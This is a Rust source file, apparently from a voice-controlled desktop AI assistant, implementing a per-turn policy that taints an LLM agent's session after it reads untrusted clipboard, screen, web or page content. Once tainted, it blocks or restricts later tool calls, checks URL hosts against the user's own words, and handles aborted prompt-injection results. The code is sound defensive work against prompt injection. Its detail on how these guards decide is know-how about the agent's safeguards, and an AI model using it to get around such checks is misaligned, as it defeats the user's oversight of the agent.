/// Backed by a single monotone [`AtomicTaintFlags`] join-semilattice (`fetch_or`), so taint
/// transitions are lock-free, atomic, and strictly monotone (`t_before ⊑ t_after`):
/// - `CLIPBOARD`, `SCREEN`, `WEB_SEARCH`, and `LOCAL_CONTENT` enforce strict default-deny on
///   all subsequent tool calls in the same turn.
/// - `JOB_OUTPUT` permits only `get_job_details`, `get_desktop_status`, and `reminder_list`.
/// - `BROWSER_NAV` permits read-only browser-taint-safe tools plus at most a single pinned
///   post-navigation `browser_act` (without `start_url` or `new_tab`); `BROWSER_CONTENT` blocks
///   `browser_act` as well.
/// - `FILE_METADATA` permits ONLY a single unambiguous pinned `file_open` or `file_preview`
///   when no other taint class is active.
/// - Taint flags are committed post-execution in [`Self::observe_tool_result`] via
///   [`classify_tool_call_taint`] ONLY when a tool call actually exposed untrusted data, with
///   [`Self::enter_parallel_batch`] deferring same-batch commits until batch completion.
/// - Validates `open_url` / `browser_navigate` / `browser_act(start_url)` hosts against user
///   transcripts, `allowed_url_hosts`, or thread-scoped approved hosts.
/// - Gates `browser_tab_control(force_pinned=true)` on hardened user confirmation plus
///   `prior_turn_refused_pinned_tab` tracking.
/// - Provides a deterministic raw-transcript check gating LLM `delegate_task(mode="execute")`.
#[derive(Debug)]
pub struct LlmTurnPolicy {
    scope: Option<RequestScope>,
    // Independent of the advertised menu. A private request belongs to
    // the local router even when a caller supplies no scope or a stale one.
    private_memory_request: bool,
    resolved_call: Option<ToolCall>,
    user_transcript: String,
    bound_x_review: bool,
    x_review_started: AtomicBool,
    claimed_actions: std::sync::Mutex<std::collections::HashSet<&'static str>>,
    screen_capture_started: AtomicBool,
    // A model probing a private tool loses permission to act for the remainder
    // of this turn, including siblings which precede the probe in a batch.
    private_access_denied: AtomicBool,
    user_thread_transcripts: Vec<String>,
    allowed_url_hosts: Vec<String>,
    approved_url_hosts: std::sync::Mutex<Vec<String>>,
    interactive_policy_approval_enabled: bool,
    active_browser_origin: Option<String>,
    taint: AtomicTaintFlags,
    single_safe_file_find_path: std::sync::Mutex<Option<String>>,
    pinned_browser_tab_id: std::sync::Mutex<Option<i64>>,
    pinned_browser_origin: std::sync::Mutex<Option<String>>,
    browser_content_context: std::sync::Mutex<Option<BrowserContentContext>>,
    saw_non_read_browser_content: AtomicBool,
    post_content_browser_approval_used: AtomicBool,
    player_toggle_started: AtomicBool,
    prior_turn_refused_pinned_tab: AtomicBool,
    saw_pinned_tab_refusal: AtomicBool,
    parallel_batch_depth: AtomicUsize,
    deferred_batch_observations: std::sync::Mutex<Vec<(ToolCall, ToolResult)>>,
    edit_veto_threshold: f64,
    decision_requests_file_edits: std::sync::Mutex<Option<f64>>,
}

/// RAII scope returned by [`LlmTurnPolicy::enter_parallel_batch`] that keeps batch-start taint
/// immutable while same-class read-only calls in a single parallel batch execute, then commits
/// all queued post-execution observations atomically when dropped.
pub struct ParallelBatchGuard<'a> {
    policy: &'a LlmTurnPolicy,
}

impl Drop for ParallelBatchGuard<'_> {
    fn drop(&mut self) {
        let prev = self
            .policy
            .parallel_batch_depth
            .fetch_sub(1, Ordering::SeqCst);
        if prev == 1 {
            let pending = {
                let mut guard = self
                    .policy
                    .deferred_batch_observations
                    .lock()
                    .unwrap_or_else(|e| e.into_inner());
                std::mem::take(&mut *guard)
            };
            for (call, result) in &pending {
                self.policy.apply_tool_result_observation(call, result);
            }
        }
    }
}

/// Declarative per-round parallel-batch isolation guard computed from [`TOOL_REGISTRY`].
///
/// Built once per LLM round via [`LlmTurnPolicy::prepare_parallel_batch`] (or
/// [`ParallelBatchPolicy::from_calls`]) and queried per call via [`ParallelBatchPolicy::check_call`],
/// keeping `brain/orchestrator.rs` free of hardcoded tool-name batch checks.
#[derive(Debug)]
pub struct ParallelBatchPolicy {
    batch_multi: bool,
    same_tool_only_tools: Vec<&'static str>,
    has_job_details: bool,
    has_bluetooth_taint: bool,
    has_browser_tool: bool,
    browser_content_count: usize,
    seen_singleton_tools: Vec<String>,
}

impl ParallelBatchPolicy {
    /// Precomputes batch-level isolation metadata from all tool calls emitted in a single round.
    pub fn from_calls(calls: &[ToolCall]) -> Self {
        let mut same_tool_only_tools: Vec<&'static str> = Vec::new();
        let mut has_job_details = false;
        let mut has_bluetooth_taint = false;
        let mut has_browser_tool = false;
        let mut browser_content_count = 0usize;

        for fc in calls {
            if let Some(entry) = lookup_tool(&fc.name) {
                match entry.batch_isolation {
                    BatchIsolation::SameToolOnly => {
                        if !same_tool_only_tools.contains(&entry.name) {
                            same_tool_only_tools.push(entry.name);
                        }
                    }
                    BatchIsolation::JobDetails => {
                        has_job_details = true;
                    }
                    BatchIsolation::BluetoothConditional => {
                        let is_power_only = matches!(
                            fc.args
                                .get("action")
                                .and_then(Value::as_str)
                                .map(|s| s.trim().to_ascii_lowercase())
                                .as_deref(),
                            Some("power_on" | "power_off" | "power_toggle")
                        );
                        if !is_power_only {
                            has_bluetooth_taint = true;
                        }
                    }
                    BatchIsolation::Browser => {
                        has_browser_tool = true;
                        if entry.browser_content {
                            browser_content_count += 1;
                        }
                    }
                    BatchIsolation::Standard | BatchIsolation::AtMostOnePerBatch => {}
                }
            }
        }

        Self {
            batch_multi: calls.len() > 1,
            same_tool_only_tools,
            has_job_details,
            has_bluetooth_taint,
            has_browser_tool,
            browser_content_count,
            seen_singleton_tools: Vec::new(),
        }
    }

    /// Evaluates origin risk class, parallel-batch isolation rules, and singleton-per-batch caps
    /// WITHOUT running [`LlmTurnPolicy::check_tool_call`]. Violations here are unconditionally
    /// hard-denied and never eligible for interactive approval overlays.
    pub fn check_batch_guards(&mut self, call: &ToolCall) -> Result<(), String> {
        if let Some(risk) =
            tool_risk(&call.name).filter(|&r| !is_risk_allowed_for_origin(r, ToolOrigin::Llm))
        {
            warn!(
                tool = %call.name,
                risk = %risk,
                "Blocked disallowed LLM tool call in brain loop"
            );
            return Err(format!(
                "Policy denied: tool '{}' ({}) cannot be invoked by the LLM; use an exact Tier-0 voice command.",
                call.name, risk
            ));
        }

        // Mixed-batch guard for untrusted-content tools.
        if self.batch_multi {
            let blocked_by_same_tool_only = self
                .same_tool_only_tools
                .iter()
                .any(|&owner| call.name != owner);
            let blocked_by_job_details =
                self.has_job_details && !is_allowed_under_job_output_taint(&call.name);
            let blocked_by_bluetooth = self.has_bluetooth_taint && call.name != "bluetooth_control";
            if blocked_by_same_tool_only || blocked_by_job_details || blocked_by_bluetooth {
                warn!(
                    tool = %call.name,
                    "Blocked tool in mixed parallel batch alongside untrusted content tool"
                );
                return Err(format!(
                    "Policy denied: {} cannot be executed in the same parallel batch as read_clipboard, get_job_details, screen_inspect, web_search, system_inspect, file_find, file_preview, memory_recall, or bluetooth_control.",
                    call.name
                ));
            }

            // Mixed-batch guard for browser tools paired with disallowed non-browser tools.
            if self.has_browser_tool
                && !is_browser_tool_name(&call.name)
                && !is_allowed_under_browser_taint(&call.name)
            {
                warn!(
                    tool = %call.name,
                    "Blocked non-browser tool in mixed parallel batch alongside browser tool"
                );
                return Err(format!(
                    "Policy denied: {} cannot be executed in the same batch as a browser tool.",
                    call.name
                ));
            }

            // Mixed-batch content-taint guard for `browser_act` alongside other browser content tools.
            let has_other_browser_content =
                self.browser_content_count > usize::from(is_browser_content_tool_name(&call.name));
            if call.name == "browser_act" && has_other_browser_content {
                warn!(
                    tool = %call.name,
                    "Blocked browser_act in mixed parallel batch alongside browser content tool"
                );
                return Err(
                    "Policy denied: browser_act cannot be executed in the same batch as another browser content tool."
                        .to_string(),
                );
            }
        }

        // Singleton-per-batch guard (e.g. permit at most ONE `file_open` per parallel batch).
        if lookup_tool(&call.name)
            .is_some_and(|e| e.batch_isolation == BatchIsolation::AtMostOnePerBatch)
        {
            if self.seen_singleton_tools.iter().any(|n| n == &call.name) {
                warn!(
                    tool = %call.name,
                    "Blocked duplicate singleton tool in the same parallel batch"
                );
                return Err(format!(
                    "Policy denied: at most one {} call is permitted per parallel batch.",
                    call.name
                ));
            }
            self.seen_singleton_tools.push(call.name.clone());
        }

        Ok(())
    }

    /// Evaluates origin risk class, parallel-batch isolation rules, singleton-per-batch caps,
    /// and per-turn [`LlmTurnPolicy::check_tool_call`] for `call`.
    pub fn check_call(&mut self, policy: &LlmTurnPolicy, call: &ToolCall) -> Result<(), String> {
        self.check_batch_guards(call)?;
        policy.check_tool_call(call)
    }
}

/// A privacy boundary in a text or locally transcribed request applies to
/// the entire request, including later source text and any auxiliary model.
pub fn asks_to_stay_local(text: &str) -> bool {
    let lower = text.to_ascii_lowercase().replace('’', "'");
    let normalized = lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '\'')
        .filter(|s| !s.is_empty() && !matches!(*s, "entirely" | "strictly" | "completely"))
        .collect::<Vec<_>>()
        .join(" ");
    let words = format!(" {normalized} ");
    [
        "local only",
        "offline only",
        "on device only",
        "only on this device",
        "on my device only",
        "keep it private",
        "keep this private",
        "keep that private",
        "keep this local",
        "keep it local",
        "keep this offline",
        "keep it offline",
        "keep this on my device",
        "keep this on this device",
        "keep this on my computer",
        "keep this on my machine",
        "keep it on my device",
        "keep this on my laptop",
        "stay on my device",
        "stay on this device",
        "process this locally",
        "do this locally",
        "use only local",
        "use a local model",
        "use the local model",
        "without the cloud",
        "without using the cloud",
        "no cloud",
        "don't use the cloud",
        "do not use the cloud",
        "dont use the cloud",
        "don't send this",
        "dont send this",
        "do not send this",
        "do not send to the cloud",
        "don't send to the cloud",
        "don't upload",
        "dont upload",
        "do not upload",
        "never upload",
        "don't share this",
        "do not share this",
        "nothing leaves this device",
        "nothing leaves my device",
    ]
    .iter()
    .any(|v| words.contains(&format!(" {v} ")))
}

pub use crate::utterance::withholds_action;

/// A narrow, local grammar shared by Tier 0 and the model correction path.
/// Previous user input may resolve "it" but never supplies the current action.
pub(crate) fn player_fullscreen_call(
    utterance: &str,
    youtube_active: bool,
    previous_user: Option<&str>,
) -> Option<ToolCall> {
    if !utterance.to_ascii_lowercase().contains("full") || withholds_action(utterance) {
        return None;
    }
    let normalized = utterance
        .to_ascii_lowercase()
        .replace([',', '.', '?', '!', '-'], " ")
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .replace("you tube", "youtube")
        .replace("full screen", "fullscreen")
        .replace("un fullscreen", "unfullscreen");
    let mut command = normalized.trim();
    for prefix in [
        "hey orca ",
        "orca ",
        "yeah ",
        "yes ",
        "ok ",
        "okay ",
        "please ",
        "can you ",
        "could you ",
        "would you ",
        "i want you to ",
        "i want you ",
        "please ",
    ] {
        command = command.strip_prefix(prefix).unwrap_or(command);
    }
    for suffix in [
        " please",
        " not the whole window",
        " not the browser window",
        " not the window",
        " not the browser",
        " only the video",
        " just the video",
    ] {
        command = command.strip_suffix(suffix).unwrap_or(command);
    }
    for prefix in [
        "go to youtube and ",
        "switch to youtube and ",
        "open youtube and ",
    ] {
        if let Some(rest) = command.strip_prefix(prefix) {
            command = rest;
            break;
        }
    }
    // Allow only one operation. Negative replies, questions about the UI,
    // app/window names and additional requests stay out of the fast path.
    const COMMANDS: &[&str] = &[
        "make", "put", "play", "show", "set", "go", "enter", "leave", "exit", "toggle", "turn",
        "take", "get", "switch",
    ];
    const OBJECTS: &[&str] = &["fullscreen", "unfullscreen", "youtube", "video", "player"];
    const MODIFIERS: &[&str] = &[
        "the", "this", "that", "it", "current", "my", "in", "into", "to", "on", "of", "out", "off",
        "mode", "only", "just", "now", "for",
    ];
    let words: Vec<_> = command.split_ascii_whitespace().collect();
    let first = words.first()?;
    if (!COMMANDS.contains(first) && !OBJECTS.contains(first))
        || !words[1..]
            .iter()
            .all(|w| OBJECTS.contains(w) || MODIFIERS.contains(w))
        || words
            .iter()
            .filter(|w| matches!(**w, "fullscreen" | "unfullscreen"))
            .count()
            != 1
    {
        return None;
    }
    let youtube = normalized.split_ascii_whitespace().any(|w| w == "youtube");
    let explicit = youtube || words.contains(&"video") || words.contains(&"player");
    let mut query_youtube = youtube;
    if !explicit {
        let prior = previous_user
            .unwrap_or_default()
            .to_ascii_lowercase()
            .replace("you tube", "youtube");
        let mentions = |token: &str| {
            prior
                .split(|c: char| !c.is_ascii_alphanumeric())
                .any(|w| w == token)
        };
        if !youtube_active && !mentions("youtube") && !mentions("video") && !mentions("player") {
            return None;
        }
        query_youtube = youtube_active || mentions("youtube");
    }
    let action = if words
        .iter()
        .any(|w| matches!(*w, "exit" | "leave" | "off" | "out" | "unfullscreen"))
    {
        "exit_fullscreen"
    } else if words.contains(&"toggle") || command == "fullscreen" {
        "toggle_fullscreen"
    } else {
        "fullscreen"
    };
    let mut args = json!({ "action": action });
    if query_youtube {
        args["tab_query"] = json!("youtube");
    }
    Some(ToolCall {
        name: "browser_media".into(),
        args,
    })
}

pub(crate) const PLAY_FIRST_YOUTUBE_VIDEO: &str =
    "Play the first video on this YouTube page. Skip ads and sponsored results.";

pub(crate) fn x_review_call() -> ToolCall {
    ToolCall {
        name: "browser_act".into(),
        args: json!({"goal":"Publish the agreed X draft after final review", "start_url":"https://x.com/compose/post", "new_tab":true}),
    }
}

impl LlmTurnPolicy {
    /// A replay or parallel retry of a toggle would undo the first call.
    pub(crate) fn begin_player_toggle(&self) -> bool {
        !self.player_toggle_started.swap(true, Ordering::SeqCst)
    }

    /// The destination is resolved by the local draft owner for one turn.
    /// This never adds x.com to the session's approved hosts.
    pub(crate) fn with_x_review(mut self, bound: bool) -> Self {
        self.bound_x_review = bound;
        self
    }

    pub(crate) fn begin_x_review(&self) -> bool {
        self.bound_x_review && !self.x_review_started.swap(true, Ordering::SeqCst)
    }

    pub(crate) fn requested_player_fullscreen(&self) -> Option<ToolCall> {
        let youtube_active = self
            .active_browser_origin()
            .and_then(|s| Url::parse(s).ok())
            .is_some_and(|url| {
                matches!(
                    url.host_str(),
                    Some("youtube.com" | "www.youtube.com" | "m.youtube.com" | "music.youtube.com")
                )
            });
        player_fullscreen_call(
            &self.user_transcript,
            youtube_active,
            self.user_thread_transcripts.last().map(String::as_str),
        )
    }

    /// Correct the *proposed* tool before allowlist, batch and dispatch checks.
    /// The target is reconstructed from speech, never from page or model data.
    pub fn player_fullscreen_override(&self, call: &ToolCall) -> Option<ToolCall> {
        match call.name.as_str() {
            "window_toggle_fullscreen" | "browser_act" => {}
            "browser_media"
                if matches!(
                    call.args.get("action").and_then(Value::as_str),
                    Some("status" | "fullscreen" | "exit_fullscreen" | "toggle_fullscreen")
                ) => {}
            _ => return None,
        }
        self.requested_player_fullscreen()
            .filter(|expected| call != expected)
    }
}

impl LlmTurnPolicy {
    pub fn new(user_transcript: impl Into<String>, allowed_url_hosts: Vec<String>) -> Self {
        let user_transcript = user_transcript.into();
        let private_memory_request =
            crate::memory_intent::personal_memory_request(&user_transcript).is_some();
        Self {
            scope: None,
            private_memory_request,
            resolved_call: None,
            user_transcript,
            bound_x_review: false,
            x_review_started: AtomicBool::new(false),
            claimed_actions: Default::default(),
            screen_capture_started: AtomicBool::new(false),
            private_access_denied: AtomicBool::new(false),
            user_thread_transcripts: Vec::new(),
            allowed_url_hosts,
            approved_url_hosts: std::sync::Mutex::new(Vec::new()),
            interactive_policy_approval_enabled: false,
            active_browser_origin: None,
            taint: AtomicTaintFlags::new(TaintFlags::NONE),
            single_safe_file_find_path: std::sync::Mutex::new(None),
            pinned_browser_tab_id: std::sync::Mutex::new(None),
            pinned_browser_origin: std::sync::Mutex::new(None),
            browser_content_context: std::sync::Mutex::new(None),
            saw_non_read_browser_content: AtomicBool::new(false),
            post_content_browser_approval_used: AtomicBool::new(false),
            player_toggle_started: AtomicBool::new(false),
            prior_turn_refused_pinned_tab: AtomicBool::new(false),
            saw_pinned_tab_refusal: AtomicBool::new(false),
            parallel_batch_depth: AtomicUsize::new(0),
            deferred_batch_observations: std::sync::Mutex::new(Vec::new()),
            edit_veto_threshold: DEFAULT_DECISION_EDIT_VETO_THRESHOLD,
            decision_requests_file_edits: std::sync::Mutex::new(None),
        }
    }

    /// Returns the current monotone [`TaintFlags`] lattice state for this turn.
    pub fn taint_flags(&self) -> TaintFlags {
        self.taint.load()
    }

    /// Monotonically joins `flags` into this turn's [`AtomicTaintFlags`] lattice state, returning
    /// the prior [`TaintFlags`]. Any non-file-metadata taint clears `single_safe_file_find_path`.
    pub fn join_taint(&self, flags: TaintFlags) -> TaintFlags {
        let prev = self.taint.join(flags);
        if flags.intersects(TaintFlags::NON_FILE_METADATA) {
            *self
                .single_safe_file_find_path
                .lock()
                .unwrap_or_else(|e| e.into_inner()) = None;
        }
        prev
    }

    /// Returns the canonical conversation-history redaction placeholder for this turn's taint
    /// state, or `None` when the turn is completely untainted.
    pub fn history_scrub_note(&self) -> Option<&'static str> {
        if self.private_access_denied.load(Ordering::Acquire) {
            return Some("[Private access refused]");
        }
        history_scrub_note(self.taint_flags())
    }

    /// Bind a production turn to the exact menu advertised to the model.
    /// The model may ignore its schema, so check this again at execution.
    pub fn with_request_scope(mut self, scope: RequestScope) -> Self {
        self.scope = Some(scope);
        self
    }

    pub(crate) fn desktop_section(&self) -> Option<&'static str> {
        self.scope.as_ref().and_then(RequestScope::desktop_section)
    }

    pub(crate) fn expected_outcome(&self) -> Option<outcomes::Expected> {
        self.scope.as_ref().and_then(|scope| scope.expected)
    }

    pub fn is_request_scoped(&self) -> bool {
        self.scope.is_some()
    }

    /// The local conversation resolver can supply one exact operation for
    /// a short follow-up. This is never set from model or page output.
    pub(crate) fn with_resolved_call(mut self, call: Option<ToolCall>) -> Self {
        self.resolved_call = call;
        self
    }

    pub(crate) fn resolved_call(&self) -> Option<&ToolCall> {
        self.resolved_call.as_ref()
    }

    fn in_scope(&self, call: &ToolCall) -> bool {
        !self.private_memory_request
            && (self.resolved_call() == Some(call)
                || self
                    .scope
                    .as_ref()
                    .is_none_or(|scope| scope.allows(&call.name)))
    }

    /// Prepares a declarative [`ParallelBatchPolicy`] for a round of LLM tool calls.
    pub fn prepare_parallel_batch(&self, calls: &[ToolCall]) -> ParallelBatchPolicy {
        // This is a permission failure, distinct from taint. No data has
        // been read. Evaluate the whole batch before dispatching any tool.
        if calls.iter().any(|call| {
            !self.in_scope(call)
                || call.name.starts_with("memory_")
                || (call.name == "screen_inspect" && !self.screen_request_matches(call))
        }) {
            self.private_access_denied.store(true, Ordering::Release);
        }
        ParallelBatchPolicy::from_calls(calls)
    }

    fn screen_request_matches(&self, call: &ToolCall) -> bool {
        let target = match call.args.get("target") {
            None => None,
            Some(Value::String(s)) => Some(s.as_str()),
            _ => return false,
        };
        validate_screen_target(target)
            .is_ok_and(|t| requested_screen_target(&self.user_transcript) == Some(t))
    }

    /// Pins a follow-up `browser_act` / `browser_badges(click)` tab ID (and its origin) when a
    /// `browser_navigate`, `browser_switch_tab`, or `browser_badges(action="show")` result
    /// succeeded and reported `tab_id` / `origin`.
    pub fn maybe_pin_browser_tab_from_result(&self, result: &ToolResult) {
        let should_pin = result.ok
            && (matches!(
                result.name.as_str(),
                "browser_navigate" | "browser_switch_tab"
            ) || (result.name == "browser_badges"
                && browser_badges_action(&result.args).as_deref() == Some("show")));
        if should_pin {
            if let Some(d) = result.data.as_ref() {
                if let Some(tid) = d.get("tab_id").and_then(Value::as_i64) {
                    self.pin_browser_tab(tid);
                }
                if let Some(orig) = d
                    .get("origin")
                    .and_then(Value::as_str)
                    .map(origin_from_url)
                    .filter(|o| !o.is_empty())
                {
                    *self
                        .pinned_browser_origin
                        .lock()
                        .unwrap_or_else(|e| e.into_inner()) = Some(orig);
                }
            }
        }
    }

    /// Records that the single allowed post-`BROWSER_CONTENT` interactive approval overlay for
    /// this turn has been granted, preventing unbounded approval re-prompts in the same turn.
    pub fn record_post_content_browser_approval(&self) {
        self.post_content_browser_approval_used
            .store(true, Ordering::SeqCst);
    }

    /// Builder variant marking whether the immediately preceding turn refused closing a pinned tab.
    pub fn with_prior_turn_refused_pinned_tab(self, refused: bool) -> Self {
        self.prior_turn_refused_pinned_tab
            .store(refused, Ordering::SeqCst);
        self
    }

    /// Sets whether the immediately preceding turn refused closing a pinned tab (gating short
    /// follow-up confirmations like `"yes"` / `"sure"` / `"close it"` for `force_pinned=true`).
    pub fn set_prior_turn_refused_pinned_tab(&mut self, refused: bool) {
        self.prior_turn_refused_pinned_tab
            .store(refused, Ordering::SeqCst);
    }

    /// Returns whether the prior turn was marked as having refused a pinned-tab close.
    pub fn prior_turn_refused_pinned_tab(&self) -> bool {
        self.prior_turn_refused_pinned_tab.load(Ordering::SeqCst)
    }

    /// Returns `true` if a `browser_tab_control` call in this turn failed with a `pinned_tab`
    /// refusal (so the caller can arm `prior_turn_refused_pinned_tab` on the next turn).
    pub fn saw_pinned_tab_refusal(&self) -> bool {
        self.saw_pinned_tab_refusal.load(Ordering::SeqCst)
    }

    /// Begins a parallel tool-call batch snapshot: observations recorded via
    /// [`Self::observe_tool_result`] during the batch are queued and committed atomically when
    /// the returned guard drops, allowing multiple read-only calls of the same safe class
    /// (e.g. two parallel `web_search` calls) to execute against batch-start taint.
    pub fn enter_parallel_batch(&self) -> ParallelBatchGuard<'_> {
        self.parallel_batch_depth.fetch_add(1, Ordering::SeqCst);
        ParallelBatchGuard { policy: self }
    }

    /// Attaches prior **user-only** transcripts from the active `SessionService` thread
    /// (NEVER assistant replies or web/clipboard outputs) for thread-aware URL host matching.
    pub fn with_user_thread_transcripts(mut self, transcripts: Vec<String>) -> Self {
        self.user_thread_transcripts = transcripts;
        self
    }

    /// Attaches thread-scoped registrable URL hosts previously approved by the user via Polkit
    /// `ApprovalOverlay` in earlier turns of the same active thread.
    pub fn with_approved_url_hosts(self, hosts: Vec<String>) -> Self {
        for host in hosts {
            self.record_approved_url_host(&host);
        }
        self
    }

    /// Enables interactive Polkit approval handoff in `BrainOrchestrator` when the caller's
    /// `ActionExecutor` has a `UrlApprovalRequester` wired (defaults to `false` so headless and
    /// unit-test callers stay strictly fail-closed before invoking raw tool closures).
    pub fn with_interactive_policy_approval(mut self, enabled: bool) -> Self {
        self.interactive_policy_approval_enabled = enabled;
        self
    }

    /// Returns `true` when interactive Polkit approval handoff is enabled for this turn.
    pub fn interactive_policy_approval_enabled(&self) -> bool {
        self.interactive_policy_approval_enabled
    }

    /// Records a user-approved registrable hostname onto this turn's policy (normalized,
    /// deduplicated, and bounded) so follow-up calls in the same turn or thread don't re-nag.
    pub fn record_approved_url_host(&self, host_or_registrable: &str) {
        let clean = normalize_allowlist_host(host_or_registrable);
        if clean.is_empty() || clean.chars().any(|c| c.is_control() || c.is_whitespace()) {
            return;
        }
        let mut guard = self
            .approved_url_hosts
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if !guard.contains(&clean) {
            if guard.len() >= MAX_TURN_APPROVED_URL_HOSTS {
                guard.remove(0);
            }
            guard.push(clean);
        }
    }

    /// Returns a cloned snapshot of registrable URL hosts approved for this turn/thread.
    pub fn approved_url_hosts(&self) -> Vec<String> {
        self.approved_url_hosts
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Attaches the currently active browser tab's normalized `http`/`https` origin so
    /// `browser_act(start_url=...)` targeting the exact same origin the user is already viewing
    /// is allowed without requiring the domain to be repeated aloud (still strictly blocked for
    /// different origins like `evil.example` and strictly blocked after clipboard, job-output,
    /// or browser-content taint).
    pub fn with_active_browser_origin(mut self, origin: Option<String>) -> Self {
        self.active_browser_origin = origin
            .as_deref()
            .map(origin_from_url)
            .filter(|o| !o.is_empty());
        self
    }

    pub fn active_browser_origin(&self) -> Option<&str> {
        self.active_browser_origin.as_deref()
    }

    pub fn with_edit_veto_threshold(mut self, threshold: f64) -> Self {
        self.edit_veto_threshold = threshold;
        self
    }

    pub fn set_decision_requests_file_edits(&self, prob: f64) {
        if prob.is_finite() {
            let mut guard = self
                .decision_requests_file_edits
                .lock()
                .unwrap_or_else(|e| e.into_inner());
            *guard = Some(prob);
        }
    }

    pub fn decision_requests_file_edits(&self) -> Option<f64> {
        *self
            .decision_requests_file_edits
            .lock()
            .unwrap_or_else(|e| e.into_inner())
    }

    /// Returns `true` when the Gemini Decisions API calibrated `requests_file_edits` probability
    /// is below `edit_veto_threshold`, vetoing LLM `execute` mode and forcing read-only `plan`.
    /// Tightens safety ONLY — never auto-upgrades `plan` -> `execute`.
    pub fn decision_vetoes_execute_mode(&self) -> bool {
        self.decision_requests_file_edits()
            .is_some_and(|p| p < self.edit_veto_threshold)
    }

    pub(crate) fn claim_action(&self, family: &'static str) -> bool {
        self.claimed_actions
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(family)
    }

    pub(crate) fn begin_screen_capture(&self) -> bool {
        !self.screen_capture_started.swap(true, Ordering::AcqRel)
    }

    pub fn user_transcript(&self) -> &str {
        &self.user_transcript
    }

    pub fn user_thread_transcripts(&self) -> &[String] {
        &self.user_thread_transcripts
    }

    pub fn is_clipboard_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::CLIPBOARD)
    }

    pub fn mark_clipboard_read(&self) {
        self.join_taint(TaintFlags::CLIPBOARD);
    }

    pub fn is_job_output_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::JOB_OUTPUT)
    }

    pub fn mark_job_output_read(&self) {
        self.join_taint(TaintFlags::JOB_OUTPUT);
    }

    pub fn is_browser_tainted(&self) -> bool {
        self.taint_flags().intersects(TaintFlags::BROWSER_ANY)
    }

    pub fn mark_browser_read(&self) {
        self.join_taint(TaintFlags::BROWSER_NAV);
    }

    pub fn is_browser_content_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::BROWSER_CONTENT)
    }

    pub fn mark_browser_content_read(&self) {
        self.join_taint(TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT);
    }

    pub fn is_screen_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::SCREEN)
    }

    pub fn mark_screen_read(&self) {
        self.join_taint(TaintFlags::SCREEN);
    }

    pub fn is_web_search_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::WEB_SEARCH)
    }

    pub fn mark_web_search_read(&self) {
        self.join_taint(TaintFlags::WEB_SEARCH);
    }

    pub fn is_local_content_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::LOCAL_CONTENT)
    }

    pub fn mark_local_content_read(&self) {
        self.join_taint(TaintFlags::LOCAL_CONTENT);
    }

    pub fn is_file_metadata_tainted(&self) -> bool {
        self.taint_flags().contains(TaintFlags::FILE_METADATA)
    }

    pub fn mark_file_metadata_read(&self) {
        self.join_taint(TaintFlags::FILE_METADATA);
    }

    pub fn single_safe_file_find_path(&self) -> Option<String> {
        self.single_safe_file_find_path
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Updates post-execution taint, pinned-tab refusal tracking, and single-safe-file pinning
    /// state from a completed tool result using the canonical [`classify_tool_call_taint`] lattice.
    ///
    /// When [`Self::enter_parallel_batch`] is active, observations are queued and committed
    /// atomically when the batch guard drops so sibling read-only calls of the same safe class
    /// evaluate against batch-start taint.
    pub fn observe_tool_result(&self, call: &ToolCall, result: &ToolResult) {
        if self.parallel_batch_depth.load(Ordering::SeqCst) > 0 {
            self.deferred_batch_observations
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .push((call.clone(), result.clone()));
            return;
        }
        self.apply_tool_result_observation(call, result);
    }

    fn apply_tool_result_observation(&self, call: &ToolCall, result: &ToolResult) {
        self.maybe_pin_browser_tab_from_result(result);

        let produced =
            classify_tool_call_taint(&result.name, &call.args, result.data.as_ref(), result.ok);
        let prev_taint = if produced.is_empty() {
            self.taint_flags()
        } else {
            self.join_taint(produced)
        };

        if produced.contains(TaintFlags::BROWSER_CONTENT) {
            let mut observed_ctx: Option<(Option<i64>, String, bool)> = None;
            if result.name == "browser_read_page" && result.ok {
                let read_origin = result
                    .data
                    .as_ref()
                    .and_then(|d| d.get("origin"))
                    .and_then(Value::as_str)
                    .map(origin_from_url)
                    .filter(|o| !o.is_empty());
                let read_tab_id = result
                    .data
                    .as_ref()
                    .and_then(|d| d.get("tab_id"))
                    .and_then(Value::as_i64);
                if let Some(origin) = read_origin {
                    observed_ctx = Some((read_tab_id, origin, false));
                }
            } else if result.name == "browser_act" {
                let aborted_injection = result
                    .data
                    .as_ref()
                    .and_then(|d| d.get("aborted_injection"))
                    .and_then(Value::as_bool)
                    .unwrap_or(false)
                    || result
                        .data
                        .as_ref()
                        .and_then(|d| d.get("status"))
                        .and_then(Value::as_str)
                        .is_some_and(|s| s.eq_ignore_ascii_case("injection_aborted"));
                if !aborted_injection {
                    let act_origin = result
                        .data
                        .as_ref()
                        .and_then(|d| d.get("final_origin").or_else(|| d.get("origin")))
                        .and_then(Value::as_str)
                        .map(origin_from_url)
                        .filter(|o| !o.is_empty());
                    let act_tab_id = result
                        .data
                        .as_ref()
                        .and_then(|d| d.get("tab_id"))
                        .and_then(Value::as_i64)
                        .or_else(|| call.args.get("tab_id").and_then(Value::as_i64))
                        .or_else(|| self.pinned_browser_tab());
                    let start_url_origin = call
                        .args
                        .get("start_url")
                        .and_then(Value::as_str)
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(origin_from_url)
                        .filter(|o| !o.is_empty());
                    if let Some(origin) = act_origin {
                        let origin_allowed = match start_url_origin.as_deref() {
                            Some(start_orig) => same_origin_or_www(&origin, start_orig),
                            None => self
                                .pinned_browser_origin()
                                .or_else(|| self.active_browser_origin.clone())
                                .as_deref()
                                .is_none_or(|exp| same_origin_or_www(&origin, exp)),
                        };
                        if origin_allowed {
                            observed_ctx = Some((act_tab_id, origin, start_url_origin.is_some()));
                        }
                    }
                }
            } else if result.name == "browser_badges"
                && result.ok
                && browser_badges_action(&call.args).as_deref() == Some("click")
            {
                let click_origin = result
                    .data
                    .as_ref()
                    .and_then(|d| d.get("origin"))
